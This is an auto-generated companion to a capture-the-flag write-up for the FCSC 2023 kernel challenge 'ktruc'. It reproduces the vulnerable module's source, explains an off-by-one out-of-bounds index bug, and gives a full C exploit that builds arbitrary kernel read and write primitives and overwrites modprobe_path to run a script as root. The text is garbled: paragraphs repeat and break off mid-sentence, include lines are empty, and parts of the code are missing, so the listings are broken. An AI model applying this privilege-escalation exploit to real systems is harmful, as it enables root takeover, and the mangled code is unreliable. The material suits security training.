# ktruc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E3A3BB50529693B`
> Repository: nobodyisnobody/write-ups
> Original path: FCSC.2023/pwn/ktruc/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/ktruc/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** FCSC.2023
**Difficulty:** 

## Description

The code source of the module was provided, as a file named pwnme.c, so no reverse was necessary. The author of the challenge also provided a DockerFile, a kernel image and an initrd, and a script to launch the vm with qemu. A quick look at the launch script is still instructive: well we can see that the kernel has smep and smap security on, and that the flag.txt file containing the flag for the challenge, will be mapped as a virtual device inside the guest, as /dev/vda Here is the source code of the kernel module; A quick resume of what it does: create a /proc/pwnme /proc entry, that can be read, written, or accessed via ioctl the ioctl interface export two functions: 1 - create function: allocate a memory chunk with kmalloc(size, GFP_KERNEL), after each allocation countvariable is increased, the chunks allocated are recorded in a table named banks[], the table size is increased after e

## Concept

The code source of the module was provided, as a file named pwnme.c, so no reverse was necessary. The author of the challenge also provided a DockerFile, a kernel image and an initrd, and a script to launch the vm with qemu. A quick look at the launch script is still instructive: well we can see that the kernel has smep and smap security on, and that the flag.txt file containing the flag for the challenge, will be mapped as a virtual device inside the guest, as /dev/vda Here is the source code of the kernel module; A quick resume of what it does: create a /proc/pwnme /proc entry, that can be read, written, or accessed via ioctl the ioctl interface export two functions: 1 - create function: allocate a memory chunk with kmalloc(size, GFP_KERNEL), after each allocation countvariable is increased, the chunks allocated are recorded in a table named banks[], the table size is increased after e

## Objective

Reproduce the documented solution for ktruc and recover the flag.

## Prerequisites

- This challenge is running on a ubuntu stock kernel version 5.19.0-35-generic #36-Ubuntu so to ease the debugging process, we can download the ubuntu version of this kernel with the debug symbols. Ubuntu provide a version of their kernel with debug symbols for every version, so no need to recompile it, you can find it on their server at this link: http://ddebs.ubuntu.com/pool/main/l/linux/linux-ima

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - Challenge description
- 1 - Challenge description (command 2)
- 1 - Challenge description (command 3)
- 1.2 A good debugging setup

## Tools

gdb, strings, file, git

## Phases

### analysis: 1 - Challenge description

The code source of the module was provided, as a file named pwnme.c, so no reverse was necessary. The author of the challenge also provided a DockerFile, a kernel image and an initrd, and a script to launch the vm with qemu. A quick look at the launch script is still instructive: well we can see that the kernel has smep and smap security on, and that the flag.txt file containing the flag for the challenge, will be mapped as a virtual device inside the guest, as /dev/vda Here is the source code o

```bash
#!/bin/sh
readonly LINUX=kinetic-server-cloudimg-amd64

qemu-system-x86_64                  \
	-cpu qemu64,+smep,+smap                                 \
	-m 512                                                  \
	-kernel $LINUX-vmlinuz-generic                          \
	-initrd initrd                                          \
	-serial stdio                                           \
	-append 'console=ttyS0 boot=ctf quiet=y'                \
	-nographic                                              \
	-monitor none                                           \
	-drive file=flag.txt,if=virtio,format=raw,readonly=true \
	"$@"
```

### analysis: 1 - Challenge description (command 2)

The code source of the module was provided, as a file named pwnme.c, so no reverse was necessary. The author of the challenge also provided a DockerFile, a kernel image and an initrd, and a script to launch the vm with qemu. A quick look at the launch script is still instructive: well we can see that the kernel has smep and smap security on, and that the flag.txt file containing the flag for the challenge, will be mapped as a virtual device inside the guest, as /dev/vda Here is the source code o

```c
/* SPDX-License-Identifier: GPL-2.0-or-later
 *
 * This program is free software: you can redistribute it and/or modify it under
 * the terms of the GNU General Public License as published by the Free Software
 * Foundation, either version 2 of the License, or (at your option) any later
 * version.
 *
 * This program is distributed in the hope that it will be useful, but WITHOUT
 * ANY WARRANTY; without even the implied warranty of MERCHANTABILITY or FITNESS
 * FOR A PARTICULAR PURPOSE. See the GNU General Public License for more
 * details.
 *
 * You should have received a copy of the GNU General Public License along with
 * this program. If not, see .
 */
#include 
#include 
#include 
#include 

#define PROC_NAME "pwnme"

struct fatptr {
	void *data;
	size_t size;
};

struct args_create { size_t size; };
struct args_switch { long index;  };

#define IOCTL_CREATE _IOW('p', 0, struct args_create)
#define IOCTL_SWITCH _IOW('p', 1, struct args_switch)

static struct fatptr *banks = NULL;
static size_t count = 0;
static long index = 0;

DEFINE_MUTEX(lock);

static int getData(void **data, size_t *length, off_t offset, size_t size)
{
	void *d;
	size_t s;

	// You must create an object first
	if(0 == count)
		return -ENXIO;

	// This can only happen during init (when count == 0)
	BUG_ON(index > count);

	// banks might be reallocated somewhere else, lock the mutex
	mutex_lock(&lock);
	d = banks[index].data;
	s = banks[index].size;
	mutex_unlock(&lock);

	*length = offset + size  count)
		return -EINVAL;

	index = args.index;
	return index;
}

static long mod_ioctl(struct file *file, unsigned int arg, unsigned long ptr)
{
	switch(arg) {
		case IOCTL_CREATE:
			return ioctl_create((struct args_create*)ptr);

		case IOCTL_SWITCH:
			return ioctl_switch((struct args_switch*)ptr);

		default:
			return -ENOSYS;
	}
}

static struct proc_dir_entry *entry;

static int __init ctor(void)
{
	static const struct proc_ops ops = {
		.proc_read  = mod_read,
		.proc_write = mod_write,
		.proc_ioctl = mod_ioctl,
	};

	entry = proc_create(PROC_NAME, 0, NULL, &ops);

	if(!entry)
		return -ENOMEM;

	return 0;
}

static void __exit dtor(void)
{
	proc_remove(entry);

	for(size_t i = 0; i < count; i++)
		kfree(banks[i].data);

	kfree(banks);
}

module_init(ctor);
module_exit(dtor);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Vulnerable device driver for FCSC 2023");
```

### analysis: 1 - Challenge description (command 3)

The code source of the module was provided, as a file named pwnme.c, so no reverse was necessary. The author of the challenge also provided a DockerFile, a kernel image and an initrd, and a script to launch the vm with qemu. A quick look at the launch script is still instructive: well we can see that the kernel has smep and smap security on, and that the flag.txt file containing the flag for the challenge, will be mapped as a virtual device inside the guest, as /dev/vda Here is the source code o

```c
struct fatptr {
	void *data;
	size_t size;
};
```

### analysis: 1.2 A good debugging setup

This challenge is running on a ubuntu stock kernel version 5.19.0-35-generic #36-Ubuntu so to ease the debugging process, we can download the ubuntu version of this kernel with the debug symbols. Ubuntu provide a version of their kernel with debug symbols for every version, so no need to recompile it, you can find it on their server at this link: http://ddebs.ubuntu.com/pool/main/l/linux/linux-image-unsigned-5.19.0-35-generic-dbgsym_5.19.0-35.36_amd64.ddeb the archive will contains the kernel an

```bash
dpkg --fsys-tarfile linux-image-unsigned-5.19.0-35-generic-dbgsym_5.19.0-35.36_amd64.ddeb | tar xf - ./usr/lib/debug/boot/vmlinux-5.19.0-35-generic --strip-components 5
```

### analysis: 1.2 A good debugging setup (command 2)

This challenge is running on a ubuntu stock kernel version 5.19.0-35-generic #36-Ubuntu so to ease the debugging process, we can download the ubuntu version of this kernel with the debug symbols. Ubuntu provide a version of their kernel with debug symbols for every version, so no need to recompile it, you can find it on their server at this link: http://ddebs.ubuntu.com/pool/main/l/linux/linux-image-unsigned-5.19.0-35-generic-dbgsym_5.19.0-35.36_amd64.ddeb the archive will contains the kernel an

```bash
dpkg --fsys-tarfile linux-image-unsigned-5.19.0-35-generic-dbgsym_5.19.0-35.36_amd64.ddeb | tar xf - ./usr/share/gdb/auto-load/boot/vmlinux-5.19.0-35-generic --strip-components 7
```

### analysis: 1.2 A good debugging setup (command 3)

This challenge is running on a ubuntu stock kernel version 5.19.0-35-generic #36-Ubuntu so to ease the debugging process, we can download the ubuntu version of this kernel with the debug symbols. Ubuntu provide a version of their kernel with debug symbols for every version, so no need to recompile it, you can find it on their server at this link: http://ddebs.ubuntu.com/pool/main/l/linux/linux-image-unsigned-5.19.0-35-generic-dbgsym_5.19.0-35.36_amd64.ddeb the archive will contains the kernel an

```bash
git clone git://git.launchpad.net/~ubuntu-kernel/ubuntu/+source/linux/+git/kinetic
mv kinetic linux-5.19.0
cd linux-5.19.0
git tag -l Ubuntu-*    # to list available sub-versions
git checkout Ubuntu-5.19.0-35.36
```

### analysis: 2 - So, where is the vuln ??!!

As always..devil is in the details.. if you look better at ioctl_switch function: It checks before changing current index if the args.index requested index is not greater than count(actual count of chunks) That could look correct, but it's not. Let's say you create 3 chunks, so the current count is 3. So the indexes of the chunks will be 0, 1, and 2. But if you choose index 3 it will pass the test if(args.index > count) and will access a chunk that does not exist. So we have a 1 chunk OOB access

```c
static long ioctl_switch(const struct args_switch __user *ptr)
{
	struct args_switch args;

if(copy_from_user(&args, ptr, sizeof(args)))
		return -EFAULT;

if(args.index > count)
		return -EINVAL;

index = args.index;
	return index;
}
```

### exploitation: 3 - How to exploit it?

First we have to talk about SLUB/SLAB allocation. Chunks of memory allocated with kmalloc and other memory allocation functions, are stored in various caches, depending on size, and of some flags. You can see a list of various caches in /proc/slabinfo We can increase our chunks count in an unlimited manner, and banks[] table will be reallocated to acomodate the new size. That means that we can make banks[]table goes in any cache size we want. But we can only add chunks, and increase the size. We

```bash
sudo cat /proc/slabinfo
```

### exploitation: 3 - How to exploit it? (command 2)

First we have to talk about SLUB/SLAB allocation. Chunks of memory allocated with kmalloc and other memory allocation functions, are stored in various caches, depending on size, and of some flags. You can see a list of various caches in /proc/slabinfo We can increase our chunks count in an unlimited manner, and banks[] table will be reallocated to acomodate the new size. That means that we can make banks[]table goes in any cache size we want. But we can only add chunks, and increase the size. We

```c
mutex_lock(&lock);
d = banks[index].data;
s = banks[index].size;
mutex_unlock(&lock);
```

### exploitation: 3 - How to exploit it? (command 3)

First we have to talk about SLUB/SLAB allocation. Chunks of memory allocated with kmalloc and other memory allocation functions, are stored in various caches, depending on size, and of some flags. You can see a list of various caches in /proc/slabinfo We can increase our chunks count in an unlimited manner, and banks[] table will be reallocated to acomodate the new size. That means that we can make banks[]table goes in any cache size we want. But we can only add chunks, and increase the size. We

```c
static struct msg_msg *alloc_msg(size_t len)
{
	struct msg_msg *msg;
	struct msg_msgseg **pseg;
	size_t alen;
    alen = min(len, DATALEN_MSG);
    msg = kmalloc(sizeof(*msg) + alen, GFP_KERNEL_ACCOUNT);
etc..
```

### analysis: 5.1 So what's the second plan ?

Well after all, we can allocate chunk with the module, so why spraying ? let's see if after some allocations, we can have one of our chunks allocated after the banks[] chunks. So let's allocate 16 chunks of 0x100 size, it will make a bank[]table of 0x100 size too (16*16), and let's see if we can have one of our chunks falling at the place where we have our OOB: Well, after a few tries, it success quite easily.. you can see in the picture above in yellow the banks[] table , with the 16 chunks all

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define TOTAL_BANKS 16

struct fatptr {
	void *data;
	size_t size;
};

struct args_create { size_t size; };
struct args_switch { long index;  };

int devfd;

#define DUMPSIZE 1024

// add a struct fatptr entry to banks table
static int addblock(int size)
{
struct args_create ac;

		ac.size = size;
		return (ioctl(devfd, 0x40087000, &ac));
}

static int changeindex(int index)
{
struct args_switch as;

	as.index = index;
	return (ioctl(devfd, 0x40087001, &as));
}

void get_flag(void){
    puts("[*] Returned to userland, setting up for fake modprobe");
    system("echo '#!/bin/sh\ncp /dev/vda /tmp/flag\nchmod 777 /tmp/flag' > /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    system("chmod +x /tmp/dummy");
    puts("[*] Run unknown file");
    system("/tmp/dummy");
    puts("[*] Hopefully flag is readable");
    system("cat /tmp/flag");
    exit(0);
}

unsigned long long modprobe_path = 0;
unsigned oobindex = 0;

void read_primitive(char *dst, char *src, int length)
{
char tmp[16];

	changeindex(oobindex);
	*(uint64_t *)tmp = src;
	*(uint64_t *)(tmp+8) = length;
	write(devfd,tmp,16);
	changeindex(TOTAL_BANKS);
	read(devfd, dst, length);
}

void write_primitive(char *dst, char *src, int length)
{
char tmp[16];

	changeindex(oobindex);
	*(uint64_t *)tmp = dst;
	*(uint64_t *)(tmp+8) = length;
	write(devfd,tmp,16);
	changeindex(TOTAL_BANKS);
	write(devfd, src, length);
}

int main(int argc, char *argv[])
{
int i;
int ret;
unsigned char buff[DUMPSIZE];
unsigned char buff2[DUMPSIZE];
unsigned char temp[16];
uint64_t leak1, kbase, kbase2, modprobe_path, gs;

	gs = 0;
	if (argc>1)
	{
		gs = strtoull(argv[1],NULL,16);
		printf("gs = 0x%llx\n", gs);
	}
	else
	{
		printf("give me gs register value as argument please...\n");
		exit(1337);
	}
	// open device
	devfd = open("/proc/pwnme", O_RDWR);
	if (devfd  %d\n", i);
			break;
		}
		// clear uneeded
		write(devfd,buff,16);;
	}
	if (i==TOTAL_BANKS)
	{
		puts("Index pointing to OOB not found.");
		exit(0);
	}
	read_primitive(buff,gs+0x202d8, 8);

	kbase = *(uint64_t *)buff;
	kbase -= 0x201b580;
	modprobe_path = kbase + 0x208b980;
	printf("Kbase = 0x%llx\n", kbase);
	printf("modprobe_path = 0x%llx\n", modprobe_path);
	
	memset(buff,0,16);
	strcpy(buff,"/tmp/x");
	write_primitive(modprobe_path, buff, 7);

	get_flag();
    close(devfd);

    return 0;
}
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `FCSC.2023/pwn/ktruc/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/ktruc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
